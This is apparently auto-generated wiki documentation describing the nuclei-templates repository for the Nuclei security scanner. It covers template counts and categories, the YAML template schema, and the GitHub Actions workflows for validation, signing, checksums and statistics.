# Page: Overview

# Overview

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.github/scripts/README.tmpl](.github/scripts/README.tmpl)
- [.github/scripts/README_CN.tmpl](.github/scripts/README_CN.tmpl)
- [.github/scripts/README_JA.tmpl](.github/scripts/README_JA.tmpl)
- [.github/scripts/README_KR.tmpl](.github/scripts/README_KR.tmpl)
- [.github/scripts/count-kev-stats.py](.github/scripts/count-kev-stats.py)
- [.github/scripts/update-readme.py](.github/scripts/update-readme.py)
- [.new-additions](.new-additions)
- [PULL_REQUEST_TEMPLATE.md](PULL_REQUEST_TEMPLATE.md)
- [README.md](README.md)
- [README_CN.md](README_CN.md)
- [README_JA.md](README_JA.md)
- [README_KR.md](README_KR.md)
- [TEMPLATES-STATS.json](TEMPLATES-STATS.json)
- [TEMPLATES-STATS.md](TEMPLATES-STATS.md)
- [TOP-10.md](TOP-10.md)
- [helpers/wordlists/wordpress-plugins.txt](helpers/wordlists/wordpress-plugins.txt)
- [helpers/wordlists/wordpress-themes.txt](helpers/wordlists/wordpress-themes.txt)
- [http/credential-stuffing/README.md](http/credential-stuffing/README.md)
- [http/cves/2023/CVE-2023-38992.yaml](http/cves/2023/CVE-2023-38992.yaml)
- [http/cves/2024/CVE-2024-23167.yaml](http/cves/2024/CVE-2024-23167.yaml)
- [http/cves/2024/CVE-2024-41667.yaml](http/cves/2024/CVE-2024-41667.yaml)
- [http/technologies/wordpress/plugins/advanced-custom-fields.yaml](http/technologies/wordpress/plugins/advanced-custom-fields.yaml)
- [http/technologies/wordpress/plugins/burst-statistics.yaml](http/technologies/wordpress/plugins/burst-statistics.yaml)
- [http/vulnerabilities/other/fumengyun-sqli.yaml](http/vulnerabilities/other/fumengyun-sqli.yaml)
- [javascript/enumeration/minecraft-enum.yaml](javascript/enumeration/minecraft-enum.yaml)
- [network/detection/esmtp-detect.yaml](network/detection/esmtp-detect.yaml)
- [network/detection/exim-detect.yaml](network/detection/exim-detect.yaml)
- [network/detection/imap-detect.yaml](network/detection/imap-detect.yaml)
- [network/detection/totemomail-smtp-detect.yaml](network/detection/totemomail-smtp-detect.yaml)
- [templates-checksum.txt](templates-checksum.txt)

</details>



The `nuclei-templates` repository is a community-curated collection of YAML-based security detection templates for the [Nuclei scanner engine](https://github.com/projectdiscovery/nuclei). These templates enable automated detection of security vulnerabilities, misconfigurations, exposed services, and technology fingerprints across web applications, cloud infrastructure, network services, and local files.

This document provides a high-level overview of the repository's structure, statistics, and core components. For detailed information about specific subsystems:

- Template organization and validation: see [Template Management System](#2)
- CVE and vulnerability detection: see [Vulnerability Database System](#3)
- Technology identification mechanisms: see [Technology Detection System](#4)
- Automated testing sequences: see [Security Workflows](#5)
- Contribution guidelines: see [Specialized Template Categories](#6)

**Sources:** [README.md:1-97](), [README.md:17-23]()

## Repository Statistics

The repository contains **11997 templates** organized across **873 directories**. The following table shows the top 10 categories across key dimensions:

| TAG | COUNT | AUTHOR | COUNT | DIRECTORY | COUNT | SEVERITY | COUNT | TYPE | COUNT |
|---|---|---|---|---|---|---|---|---|---|
| vuln | 6621 | dhiyaneshdk | 2100 | http | 10890 | info | 4997 | file | 447 |
| cve | 4221 | daffainfo | 949 | cloud | 663 | high | 2893 | dns | 33 |
| discovery | 3717 | princechaddha | 867 | file | 447 | medium | 2789 | | |
| vkev | 1769 | dwisiswant0 | 807 | code | 286 | critical | 1788 | | |
| wordpress | 1643 | pussycat0x | 792 | network | 281 | low | 504 | | |
| panel | 1523 | ritikchaddha | 775 | dast | 249 | unknown | 58 | | |
| wp-plugin | 1459 | rxerium | 644 | workflows | 206 | | | | |
| exposure | 1443 | 0x_akoko | 398 | javascript | 121 | | | | |
| xss | 1403 | pikpikcu | 353 | ssl | 38 | | | | |
| osint | 1131 | theamanrawat | 336 | dns | 30 | | | | |

**Sources:** [README.md:37-60](), [TEMPLATES-STATS.md:1-13](), [TOP-10.md:1-13]()

### Known Exploited Vulnerabilities (KEV) Coverage

The `nuclei-templates` repository provides extensive coverage for vulnerabilities actively exploited in the wild, integrating data from both CISA KEV and VulnCheck KEV catalogs.

| KEV Source | Templates | Description |
|---|---|---|
| 🔴 **CISA KEV** | 454 | [CISA Known Exploited Vulnerabilities Catalog](https://www.cisa.gov/known-exploited-vulnerabilities-catalog) |
| 🟠 **VulnCheck KEV** | 1449 | [VulnCheck KEV](https://vulncheck.com/kev) - Enhanced vulnerability intelligence |
| 🟢 **Both Sources** | 407 | Templates covering vulnerabilities in both catalogs |

**Total unique KEV templates: 1496**. Users can scan for these actively exploited vulnerabilities using `nuclei -tags kev,vkev` [README.md:41-52]().

**Sources:** [README.md:41-52](), [.github/scripts/README.tmpl:47-51]()

## Template Collection Architecture

```mermaid
graph TB
    subgraph "Protocol-Based Organization"
        HTTP["http/<br/>10,890 templates<br/>90% of collection"]
        CLOUD["cloud/<br/>663 templates<br/>AWS, Azure, GCP, Alibaba"]
        NETWORK["network/<br/>281 templates<br/>TCP, UDP protocols"]
        FILE["file/<br/>447 templates<br/>Local file checks"]
        CODE["code/<br/>286 templates<br/>Source code analysis"]
        OTHER["Other Protocols<br/>DNS: 30<br/>SSL: 38<br/>JavaScript: 121<br/>DAST: 249<br/>Workflows: 206"]
    end
    
    subgraph "HTTP Template Categories"
        CVES["cves/<br/>4,221 CVE templates<br/>Organized by year"]
        PANELS["exposed-panels/<br/>1,523 templates<br/>Admin interfaces"]
        TECH["technologies/<br/>Fingerprinting<br/>WordPress, favicon, etc."]
        VULN["vulnerabilities/<br/>Generic exploits<br/>SQLi, XSS, RCE"]
        MISCONFIG["misconfiguration/<br/>Security issues<br/>Defaults, configs"]
        DEFLOGIN["default-logins/<br/>336 templates<br/>Credential checks"]
    end
    
    subgraph "Management Files"
        NEWADDS[".new-additions<br/>Recent template tracking"]
        CHECKSUM["templates-checksum.txt<br/>SHA1 integrity hashes"]
        IGNORE[".nuclei-ignore<br/>Exclusion rules"]
        STATS["TEMPLATES-STATS.json<br/>Metadata aggregation"]
    end
    
    HTTP --> CVES
    HTTP --> PANELS
    HTTP --> TECH
    HTTP --> VULN
    HTTP --> MISCONFIG
    HTTP --> DEFLOGIN
    
    CVES -.tracked by.-> NEWADDS
    CVES -.verified by.-> CHECKSUM
    CVES -.filtered by.-> IGNORE
    
    style HTTP fill:#f9f9f9,stroke:#333,stroke-width:2px
    style CVES fill:#ffe6e6,stroke:#333,stroke-width:2px
    style CHECKSUM fill:#e6f3ff,stroke:#333,stroke-width:2px
```

**Directory Structure:** The repository organizes templates hierarchically by protocol and detection purpose. HTTP templates dominate at 90% of the collection, further subdivided into functional categories. Cloud templates target infrastructure misconfigurations across major providers. Network templates detect protocol-level vulnerabilities over TCP/UDP.

**Sources:** [TEMPLATES-STATS.md:3-5](), [TEMPLATES-STATS.json:1-100](), [templates-checksum.txt:1-100]()

## Template File Format and Structure

Templates are YAML files following a specific schema. Each template represents a discrete security check:

```mermaid
graph LR
    subgraph "Template Components"
        YAML["YAML Template File<br/>example.yaml"]
        INFO["info:<br/>id, name, author<br/>severity, tags"]
        REQUESTS["http/network/file/javascript:<br/>Request definitions<br/>Payloads"]
        MATCHERS["matchers:<br/>Detection logic<br/>Regex, word, DSL"]
        EXTRACTORS["extractors:<br/>Data extraction<br/>Regex, JSON, XPath"]
    end
    
    YAML --> INFO
    YAML --> REQUESTS
    YAML --> MATCHERS
    YAML --> EXTRACTORS
    
    REQUESTS -.references.-> HELPERS["helpers/<br/>wordpress/plugins/<br/>wordpress/themes/<br/>wordlists/"]
    
    style YAML fill:#f9f9f9,stroke:#333,stroke-width:2px
    style HELPERS fill:#fff4e6,stroke:#333,stroke-width:2px
```

**Example Template Reference:** The `minecraft-enum` template [javascript/enumeration/minecraft-enum.yaml:1-51]() demonstrates the use of JavaScript for network interaction:
- The `info` section defines metadata such as `id`, `name`, `author`, `severity`, `description`, `reference`, `metadata`, and `tags` [javascript/enumeration/minecraft-enum.yaml:1-15]().
- A `pre-condition` checks if the target port is open [javascript/enumeration/minecraft-enum.yaml:18-19]().
- The `code` block uses `nuclei/net` to establish a TCP connection, send a hexadecimal string, and receive a response [javascript/enumeration/minecraft-enum.yaml:21-25]().
- It then parses the response to extract `version`, `description`, `onlinePlayers`, and `maxPlayers` [javascript/enumeration/minecraft-enum.yaml:29-32]().
- `matchers` and `extractors` use DSL functions to validate success and extract the full response [javascript/enumeration/minecraft-enum.yaml:41-51]().

Another example is the OpenAM template [http/cves/2024/CVE-2024-41667.yaml:1-195]() which uses a `flow` to chain multiple HTTP requests for authentication and exploitation. It defines `variables` for username and password [http/cves/2024/CVE-2024-41667.yaml:32-35]() and uses `matchers` and `extractors` to process responses and extract session IDs and other relevant data across the flow [http/cves/2024/CVE-2024-41667.yaml:48-63]().

**Sources:** [javascript/enumeration/minecraft-enum.yaml:1-51](), [http/cves/2024/CVE-2024-41667.yaml:1-195](), [http/credential-stuffing/README.md:1-73]()

## Quality Control and Integrity Systems

The repository employs multiple mechanisms to ensure template quality and prevent tampering:

| System | File | Purpose | Update Frequency |
|---|---|---|---|
| Checksum Verification | `templates-checksum.txt` | SHA1 hashes for all templates | Every commit |
| Change Tracking | `.new-additions` | Recently added/modified templates | Daily |
| Exclusion Rules | `.nuclei-ignore` | Templates excluded from execution | Manual |
| Template Signing | GitHub Actions | Cryptographic signatures | On merge |
| Validation Pipeline | 3-stage workflow | Lint, validate, weak matcher test | Per PR |

**Checksum Format:** Each line in [templates-checksum.txt:1-100]() follows the pattern:
```
path/to/template.yaml:sha1_hash
```

**Change Tracking:** The [.new-additions:1-80]() file lists recently modified templates, with the latest CVEs appearing at the top (e.g., CVE-2026 entries at lines 14-57).

**Sources:** [templates-checksum.txt:1-100](), [.new-additions:1-80]()

## Metadata and Statistics Generation

Automated workflows generate comprehensive statistics about the template collection:

```mermaid
graph TB
    subgraph "Input Sources"
        TEMPLATES["11,997 Template Files<br/>.yaml across 873 dirs"]
        CVEJSON["cves.json<br/>CVE metadata aggregation"]
    end
    
    subgraph "Generated Artifacts"
        STATSJSON["TEMPLATES-STATS.json<br/>Full statistics"]
        STATSMD["TEMPLATES-STATS.md<br/>Human-readable tables"]
        TOP10["TOP-10.md<br/>Top 10 summaries"]
        README["README.md<br/>Embedded statistics"]
    end
    
    subgraph "Statistical Dimensions"
        BYTAG["By Tag<br/>cve, panel, xss, etc."]
        BYAUTHOR["By Author<br/>Top contributors"]
        BYDIR["By Directory<br/>http, cloud, network"]
        BYSEV["By Severity<br/>critical, high, medium, low"]
        BYTYPE["By Type<br/>file, dns"]
    end
    
    TEMPLATES --> STATSJSON
    CVEJSON --> STATSJSON
    
    STATSJSON --> STATSMD
    STATSJSON --> TOP10
    STATSJSON --> README
    
    STATSJSON --> BYTAG
    STATSJSON --> BYAUTHOR
    STATSJSON --> BYDIR
    STATSJSON --> BYSEV
    STATSJSON --> BYTYPE
    
    style STATSJSON fill:#e6f3ff,stroke:#333,stroke-width:2px
    style TEMPLATES fill:#f9f9f9,stroke:#333,stroke-width:2px
```

**Statistics Schema:** The [TEMPLATES-STATS.json:1-100]() file contains arrays for each dimension:
- `tags[]`: Objects with `{name, count}` for all template tags
- `authors[]`: Contributor statistics
- `directories[]`: Template counts by directory
- `severity[]`: Distribution across severity levels
- `type[]`: Protocol type distribution

**Presentation Formats:** Statistics are rendered in multiple formats for different audiences - JSON for programmatic access, Markdown tables for documentation, and embedded snippets for the main README.

**Sources:** [TEMPLATES-STATS.json:1-100](), [TEMPLATES-STATS.md:1-100](), [TOP-10.md:1-13](), [README.md:37-60]()

## Community and Contribution Ecosystem

The repository is maintained by a global community with standardized contribution processes:

**Top Contributors (by template count):**
1. dhiyaneshdk: 2100 templates
2. daffainfo: 949 templates
3. princechaddha: 867 templates
4. dwisiswant0: 807 templates
5. pussycat0x: 792 templates

**Contribution Channels:**
- GitHub Pull Requests (template submissions) [README.md:28-29]()
- GitHub Issues (bug reports, feature requests) [README.md:86]()
- GitHub Discussions (Q&A forum) [README.md:94]()
- Discord Server (real-time community support) [README.md:99]()
- Twitter @pdnuclei (announcements) [README.md:100]()

**Licensing:** All templates are released under the MIT License ([templates-checksum.txt:3]()), allowing free use, modification, and distribution with attribution.

**Sources:** [README.md:68-96](), [README_KR.md:70-96](), [templates-checksum.txt:3](), [TEMPLATES-STATS.md:3]()

## Repository Lifecycle and Automation

```mermaid
graph LR
    subgraph "Daily Automated Tasks"
        CRON["Daily Cron Jobs"]
        WPSCRAPER["WordPress Plugin<br/>Version Scraper"]
        WPDATA["helpers/wordlists/<br/>wordpress-plugins.txt"]
    end
    
    subgraph "On Commit/Merge"
        COMMIT["Git Push/Merge"]
        CHECKSUMGEN["Generate<br/>templates-checksum.txt"]
        NEWADDSUPD["Update<br/>.new-additions"]
        STATSGEN["Generate<br/>TEMPLATES-STATS.*"]
        SIGN["Template Signing<br/>Cryptographic"]
    end
    
    subgraph "Weekly Tasks"
        WEEKLY["Weekly Schedule"]
        CVEJSON["Update cves.json<br/>CVE metadata sync"]
    end
    
    CRON --> WPSCRAPER
    WPSCRAPER --> WPDATA
    
    COMMIT --> CHECKSUMGEN
    COMMIT --> NEWADDSUPD
    COMMIT --> SIGN
    SIGN --> STATSGEN
    
    WEEKLY --> CVEJSON
    
    style WPDATA fill:#fff4e6,stroke:#333,stroke-width:2px
    style CHECKSUMGEN fill:#e6f3ff,stroke:#333,stroke-width:2px
    style STATSGEN fill:#e6f3ff,stroke:#333,stroke-width:2px
```

**Automation Systems:** GitHub Actions orchestrate various workflows handling validation, metadata generation, signing, and data updates. The WordPress plugin scraper runs daily to maintain current version data at [helpers/wordlists/wordpress-plugins.txt:1-850](), enabling accurate version-based vulnerability detection.

**Data Freshness:** The [.new-additions:1-80]() file shows recent activity, with CVE-2026 templates appearing (lines 14-57), indicating active maintenance and rapid incorporation of new vulnerabilities.

**Sources:** [.new-additions:1-80](), [helpers/wordlists/wordpress-plugins.txt:1-850](), [helpers/wordlists/wordpress-themes.txt:1-100]()

---

# Page: Template Management System

# Template Management System

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.github/scripts/wordpress-plugins-update-requirements.txt](.github/scripts/wordpress-plugins-update-requirements.txt)
- [.github/scripts/wordpress-plugins-update.py](.github/scripts/wordpress-plugins-update.py)
- [.github/workflows/autoassign.yml](.github/workflows/autoassign.yml)
- [.github/workflows/cve2json.yml](.github/workflows/cve2json.yml)
- [.github/workflows/new-templates.yml](.github/workflows/new-templates.yml)
- [.github/workflows/readme-update.yml](.github/workflows/readme-update.yml)
- [.github/workflows/template-checksum.yml](.github/workflows/template-checksum.yml)
- [.github/workflows/template-sign.yml](.github/workflows/template-sign.yml)
- [.github/workflows/templateman.yml](.github/workflows/templateman.yml)
- [.github/workflows/templates-stats.yml](.github/workflows/templates-stats.yml)
- [.github/workflows/tests.yml](.github/workflows/tests.yml)
- [.github/workflows/wordpress-plugins-update.yml](.github/workflows/wordpress-plugins-update.yml)
- [.new-additions](.new-additions)
- [.nuclei-ignore](.nuclei-ignore)
- [helpers/wordlists/wordpress-plugins.txt](helpers/wordlists/wordpress-plugins.txt)
- [helpers/wordlists/wordpress-themes.txt](helpers/wordlists/wordpress-themes.txt)
- [http/cves/2014/CVE-2014-9608.yaml](http/cves/2014/CVE-2014-9608.yaml)
- [http/cves/2023/CVE-2023-38992.yaml](http/cves/2023/CVE-2023-38992.yaml)
- [http/cves/2024/CVE-2024-23167.yaml](http/cves/2024/CVE-2024-23167.yaml)
- [http/cves/2024/CVE-2024-41667.yaml](http/cves/2024/CVE-2024-41667.yaml)
- [http/technologies/wordpress/plugins/advanced-custom-fields.yaml](http/technologies/wordpress/plugins/advanced-custom-fields.yaml)
- [http/technologies/wordpress/plugins/burst-statistics.yaml](http/technologies/wordpress/plugins/burst-statistics.yaml)
- [http/vulnerabilities/other/fumengyun-sqli.yaml](http/vulnerabilities/other/fumengyun-sqli.yaml)
- [javascript/enumeration/minecraft-enum.yaml](javascript/enumeration/minecraft-enum.yaml)
- [network/detection/esmtp-detect.yaml](network/detection/esmtp-detect.yaml)
- [network/detection/exim-detect.yaml](network/detection/exim-detect.yaml)
- [network/detection/imap-detect.yaml](network/detection/imap-detect.yaml)
- [network/detection/totemomail-smtp-detect.yaml](network/detection/totemomail-smtp-detect.yaml)
- [templates-checksum.txt](templates-checksum.txt)

</details>



## Purpose and Scope

The Template Management System in the nuclei-templates repository governs the organization, validation, tracking, and maintenance of all security scanning templates. Its primary responsibilities are to:

- Enforce a consistent directory and metadata structure for templates.
- Automate validation, signing, and integrity verification.
- Track new, changed, and excluded templates.
- Maintain up-to-date statistics and metadata for the template collection.

This page documents the system's architecture, key files, automation workflows, and quality assurance mechanisms. For details on template structure and categorization, see [Template Structure and Organization](#2.1). For exclusion rules, see [Template Exclusion Rules](#2.3).

Sources: [.new-additions:1-64](), [templates-checksum.txt:1-597](), [.github/workflows/template-checksum.yml:1-34](), [.github/workflows/new-templates.yml:1-36](), [.github/workflows/template-sign.yml:1-78]()

## Template System Architecture

### Template Organization and Key Files

#### Diagram: Repository Directory and File Structure

```mermaid
flowchart TD
    subgraph "nuclei-templates Repository"
        ROOT["/ (repo root)"]
        ROOT --> DIR_HTTP["http/"]
        ROOT --> DIR_CLOUD["cloud/"]
        ROOT --> DIR_NETWORK["network/"]
        ROOT --> DIR_FILE["file/"]
        ROOT --> DIR_CODE["code/"]
        ROOT --> DIR_JAVASCRIPT["javascript/"]
        ROOT --> DIR_HELPERS["helpers/"]
        ROOT --> FILE_NEWADDS[".new-additions"]
        ROOT --> FILE_CHECKSUM["templates-checksum.txt"]
        ROOT --> FILE_IGNORE[".nuclei-ignore"]
        ROOT --> FILE_STATS["TEMPLATES-STATS.md"]
        ROOT --> FILE_CVEJSON["cves.json"]
        DIR_HELPERS --> WORDLISTS["helpers/wordlists/"]
        DIR_HELPERS --> WPPLUGINS["helpers/wordpress/plugins/"]
    end
```

- Template directories (`http/`, `cloud/`, etc.) contain YAML template files, organized by protocol and detection type.
- `.new-additions` lists templates added since the last release.
- `templates-checksum.txt` stores integrity hashes for all templates and key files.
- `helpers/` contains supporting data (e.g., wordlists, plugin version files).

Sources: [.new-additions:1-64](), [templates-checksum.txt:1-597](), [helpers/wordlists/wordpress-plugins.txt:1-1000]()

### Core Template Management Files

| File | Description |
|------|-------------|
| `.new-additions` | Tracks newly added templates since the last release. |
| `templates-checksum.txt` | Stores SHA1 checksums for all templates and key files for integrity verification. |
| `.nuclei-ignore` | Lists templates to be excluded from execution (see [Template Exclusion Rules](#2.3)). |
| `helpers/wordlists/` | Wordlists and supporting data for template payloads. |
| `helpers/wordpress/plugins/` | Version files for WordPress plugin detection templates. |
| `TEMPLATES-STATS.md` / `TEMPLATES-STATS.json` | Generated statistics and metrics for the template collection. |
| `cves.json` | Aggregated CVE metadata for vulnerability templates. |

Sources: [.new-additions:1-64](), [templates-checksum.txt:1-597](), [helpers/wordlists/wordpress-plugins.txt:1-1000](), [.github/workflows/cve2json.yml:1-32]()

## Template Processing and Automation Workflows

### Diagram: Template Lifecycle and Automation (Code Entity Mapping)

```mermaid
flowchart TD
    A["Contributor (PR)"] --> B["Pull Request"]
    B --> C[".github/workflows/tests.yml"]
    C --> D["YAML Lint (yamllint)"]
    C --> E["Nuclei Validate (nuclei -validate)"]
    C --> F["Weak Matcher Checks (weak-matcher-checks.sh)"]
    D --> G["Validation Passed"]
    E --> G
    F --> G
    G --> H["Merge to main"]
    H --> I[".github/workflows/template-sign.yml"]
    I --> J["nuclei -sign"]
    J --> K["Templates Signed"]
    H --> L[".github/workflows/template-checksum.yml"]
    L --> M["projectdiscovery/actions/generate/checksum@v1"]
    M --> N["templates-checksum.txt"]
    H --> O[".github/workflows/new-templates.yml"]
    O --> P["Generate .new-additions"]
    H --> Q[".github/workflows/templates-stats.yml"]
    Q --> R["Generate TEMPLATES-STATS.md/json, TOP-10.md"]
```

- Each workflow step is mapped to a specific workflow file or script.
- Validation, signing, checksum, and statistics are all automated via GitHub Actions.

Sources: [.github/workflows/tests.yml:1-84](), [.github/workflows/template-sign.yml:1-78](), [.github/workflows/template-checksum.yml:1-34](), [.github/workflows/new-templates.yml:1-36](), [.github/workflows/templates-stats.yml:1-40]()

### Template Addition and Update Process

| Step | Description | Code/Workflow |
|------|-------------|--------------|
| 1 | Contributor creates/updates `.yaml` template | Manual |
| 2 | Submit via Pull Request | GitHub |
| 3 | Lint, validate, and weak matcher checks | `.github/workflows/tests.yml` |
| 4 | If passed, PR is merged | GitHub |
| 5 | Templates are signed | `.github/workflows/template-sign.yml` |
| 6 | Checksums are generated | `.github/workflows/template-checksum.yml` |
| 7 | `.new-additions` is updated | `.github/workflows/new-templates.yml` |
| 8 | Statistics and metadata are regenerated | `.github/workflows/templates-stats.yml` |

Sources: [.github/workflows/tests.yml:1-84](), [.github/workflows/template-sign.yml:1-78](), [.github/workflows/template-checksum.yml:1-34](), [.github/workflows/new-templates.yml:1-36](), [.github/workflows/templates-stats.yml:1-40](), [.new-additions:1-64]()

### Integrity Verification System

#### Diagram: Checksum Generation and Verification (Code Entity Mapping)

```mermaid
flowchart TD
    TEMPLATES["*.yaml files"] --> GEN["projectdiscovery/actions/generate/checksum@v1"]
    GEN --> CHECKSUMTXT["templates-checksum.txt"]
    CHECKSUMTXT --> VERIFY["Compare SHA1 on update"]
    VERIFY -->|Match| OK["Integrity Verified"]
    VERIFY -->|No Match| FAIL["Integrity Failure"]
```

- The `templates-checksum.txt` file is generated and updated by the `template-checksum.yml` workflow.
- Each template's SHA1 hash is checked to detect unauthorized or accidental changes.

Sources: [templates-checksum.txt:1-597](), [.github/workflows/template-checksum.yml:1-34]()

## Automation System

The Template Management System uses several GitHub Actions workflows for automation:

| Workflow | File | Main Function |
|----------|------|--------------|
| Template Checksum | `.github/workflows/template-checksum.yml` | Generate/update `templates-checksum.txt` |
| Template Sign | `.github/workflows/template-sign.yml` | Sign templates for authenticity |
| New Template List | `.github/workflows/new-templates.yml` | Update `.new-additions` with new templates |
| Templates Stats | `.github/workflows/templates-stats.yml` | Generate `TEMPLATES-STATS.md/json`, `TOP-10.md` |
| CVE to JSON | `.github/workflows/cve2json.yml` | Aggregate CVE metadata into `cves.json` |
| WordPress Plugins Update | `.github/workflows/wordpress-plugins-update.yml` | Update WordPress plugin version helpers/templates |

Sources: [.github/workflows/template-checksum.yml:1-34](), [.github/workflows/template-sign.yml:1-78](), [.github/workflows/new-templates.yml:1-36](), [.github/workflows/templates-stats.yml:1-40](), [.github/workflows/cve2json.yml:1-32](), [.github/workflows/wordpress-plugins-update.yml:1-35]()

### New Template Tracking System

#### Diagram: New Template Detection and Recording

```mermaid
flowchart TD
    TAG["New Release Tag"] --> DIFF["git diff (new-templates.yml)"]
    DIFF --> EXTRACT["Extract *.yaml paths"]
    EXTRACT --> WRITE["Write to .new-additions"]
```

- The `new-templates.yml` workflow compares the current state to the last release tag and writes new template paths to `.new-additions`.

Sources: [.github/workflows/new-templates.yml:1-36](), [.new-additions:1-64]()

## Specialized Template Update Processes

Some template categories are maintained by dedicated automation. For example, WordPress plugin detection templates are updated daily.

#### Diagram: WordPress Plugin Template Update Automation

```mermaid
flowchart TD
    SCHED["Scheduled (cron)"] --> WPUPDATE[".github/workflows/wordpress-plugins-update.yml"]
    WPUPDATE --> SCRIPT[".github/scripts/wordpress-plugins-update.py"]
    SCRIPT --> FETCH["Fetch plugin list from wordpress.org"]
    FETCH --> EXTRACT["Extract latest version from readme.txt"]
    EXTRACT --> WRITEHELPER["Write helpers/wordpress/plugins/*.txt"]
    EXTRACT --> WRITETEMPLATE["Write http/technologies/wordpress/plugins/*.yaml"]
```

- The workflow fetches plugin data, extracts versions, and updates both helper files and detection templates.

Sources: [.github/workflows/wordpress-plugins-update.yml:1-35](), [.github/scripts/wordpress-plugins-update.py:1-185](), [helpers/wordpress/plugins/advanced-custom-fields.txt:1](), [http/technologies/wordpress/plugins/advanced-custom-fields.yaml:1-49]()

## Template Statistics and Metrics

#### Diagram: Statistics Generation Workflow

```mermaid
flowchart TD
    REPO["Template Files"] --> STATSWF[".github/workflows/templates-stats.yml"]
    STATSWF --> GENMD["Generate TEMPLATES-STATS.md"]
    STATSWF --> GENJSON["Generate TEMPLATES-STATS.json"]
    STATSWF --> GENTOP["Generate TOP-10.md"]
```

- The workflow produces Markdown and JSON reports, and a top-10 summary, for repository metrics and documentation.

Sources: [.github/workflows/templates-stats.yml:1-40]()

## Integration with External Systems

The Template Management System supports integration with external tools and databases by providing up-to-date lists of new templates (`.new-additions`), checksums, and statistics. These files can be consumed by external automation, dashboards, or security platforms.

Sources: [.new-additions:1-64](), [templates-checksum.txt:1-597](), [TEMPLATES-STATS.md:1-1000]()

## Template Quality Assurance

#### Diagram: Template Validation and Testing Pipeline

```mermaid
flowchart TD
    PR["Pull Request"] --> LINT["YAML Lint (yamllint)"]
    LINT --> VALIDATE["nuclei -validate"]
    LINT --> WEAK["weak-matcher-checks.sh"]
    VALIDATE --> QA["Quality Gate"]
    WEAK --> QA
    QA --> COMMENT["PR Comment (auto)"]
```

- Linting checks YAML syntax.
- Validation checks template structure and logic.
- Weak matcher checks reduce false positives.
- Results are posted automatically to the PR.

Sources: [.github/workflows/tests.yml:1-84]()

## Conclusion

The Template Management System is a sophisticated infrastructure that handles the organization, validation, processing, and tracking of security scanning templates in the nuclei-templates repository. Through automated workflows, integrity verification mechanisms, and specialized update processes, it ensures that the template collection remains high-quality, reliable, and up-to-date, supporting the broader security scanning ecosystem.

---

# Page: Template Structure and Organization

# Template Structure and Organization

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.new-additions](.new-additions)
- [TEMPLATES-STATS.json](TEMPLATES-STATS.json)
- [TEMPLATES-STATS.md](TEMPLATES-STATS.md)
- [TOP-10.md](TOP-10.md)
- [file/logs/aspnet-framework-exceptions.yaml](file/logs/aspnet-framework-exceptions.yaml)
- [file/logs/nodejs-framework-exceptions.yaml](file/logs/nodejs-framework-exceptions.yaml)
- [helpers/wordlists/wordpress-plugins.txt](helpers/wordlists/wordpress-plugins.txt)
- [helpers/wordlists/wordpress-themes.txt](helpers/wordlists/wordpress-themes.txt)
- [http/cves/2023/CVE-2023-38992.yaml](http/cves/2023/CVE-2023-38992.yaml)
- [http/cves/2024/CVE-2024-23167.yaml](http/cves/2024/CVE-2024-23167.yaml)
- [http/cves/2024/CVE-2024-41667.yaml](http/cves/2024/CVE-2024-41667.yaml)
- [http/technologies/wordpress/plugins/advanced-custom-fields.yaml](http/technologies/wordpress/plugins/advanced-custom-fields.yaml)
- [http/technologies/wordpress/plugins/burst-statistics.yaml](http/technologies/wordpress/plugins/burst-statistics.yaml)
- [http/vulnerabilities/other/fumengyun-sqli.yaml](http/vulnerabilities/other/fumengyun-sqli.yaml)
- [http/vulnerabilities/yonyou/yonyou-nc-lfi.yaml](http/vulnerabilities/yonyou/yonyou-nc-lfi.yaml)
- [javascript/enumeration/minecraft-enum.yaml](javascript/enumeration/minecraft-enum.yaml)
- [network/detection/esmtp-detect.yaml](network/detection/esmtp-detect.yaml)
- [network/detection/exim-detect.yaml](network/detection/exim-detect.yaml)
- [network/detection/imap-detect.yaml](network/detection/imap-detect.yaml)
- [network/detection/totemomail-smtp-detect.yaml](network/detection/totemomail-smtp-detect.yaml)
- [network/detection/unauth-java-message-broker-detect.yaml](network/detection/unauth-java-message-broker-detect.yaml)
- [templates-checksum.txt](templates-checksum.txt)

</details>



This page details the YAML structure of Nuclei templates, their directory hierarchy across multiple protocol domains (http, cloud, network, etc.), and their categorization by tags, severity, and type. Understanding this organization is crucial for both creating and maintaining templates effectively in the nuclei-templates repository.

---

## Template File Format and Internal Structure

Nuclei templates are written in a strict YAML format and define vulnerability detection logic through multiple layers of metadata and requests. The core template YAML consists of:

- **Identifier and Metadata:** Unique ID, descriptive info block, classification, and metadata
- **Request Definitions:** Protocol-specific requests such as HTTP, network, cloud APIs, files, etc.
- **Matchers and Extractors:** Conditions to identify vulnerabilities and extract data from target responses
- **Workflow and Variables:** Flow control and dynamic variable substitutions

### Template Structure Diagram

```mermaid
graph TD
    Template["Nuclei Template (.yaml)"]

    Template --> Metadata["Metadata Section"]
    Template --> RequestDef["Request Definitions"]
    Template --> Matchers["Matchers"]
    Template --> Extractors["Extractors"]
    Template --> Flow["Flow Control"]
    Template --> Variables["Variables"]

    Metadata --> ID["id"]
    Metadata --> Info["info block"]
    Metadata --> Classification["classification block"]
    Metadata --> Meta["metadata block"]
    Metadata --> Tags["tags"]

    Info --> Name["name"]
    Info --> Author["author"]
    Info --> Severity["severity"]
    Info --> Description["description"]
    Info --> Remediation["remediation"]
    Info --> Reference["reference"]

    RequestDef --> HTTP["http"]
    RequestDef --> Cloud["cloud"]
    RequestDef --> Network["network"]
    RequestDef --> DNS["dns"]
    RequestDef --> File["file"]
    RequestDef --> SSL["ssl"]
    RequestDef --> Javascript["javascript"]
    RequestDef --> Code["code"]

    Matchers --> WordMatcher["word"]
    Matchers --> RegexMatcher["regex"]
    Matchers --> StatusMatcher["status"]
    Matchers --> DSLMatcher["dsl"]
    Matchers --> BinaryMatcher["binary"]
    Matchers --> SizeMatcher["size"]
    Matchers --> XPathMatcher["xpath"]

    Extractors --> RegexExtractor["regex"]
    Extractors --> DSLExtractor["dsl"]
    Extractors --> KvalExtractor["kval"]
    
    Flow --> FlowDirective["flow"]
    Variables --> VariableDefs["variables"]
```

Sources: [http/cves/2023/CVE-2023-6063.yaml:1-72](), [http/technologies/favicon-detect.yaml:1-25](), [http/cves/2024/CVE-2024-1380.yaml:1-92]()

---

## Key Template Components Explained

### 1. Metadata Section

- **id:** Unique identifier matching the file's YAML name (e.g., `CVE-2024-1380`)
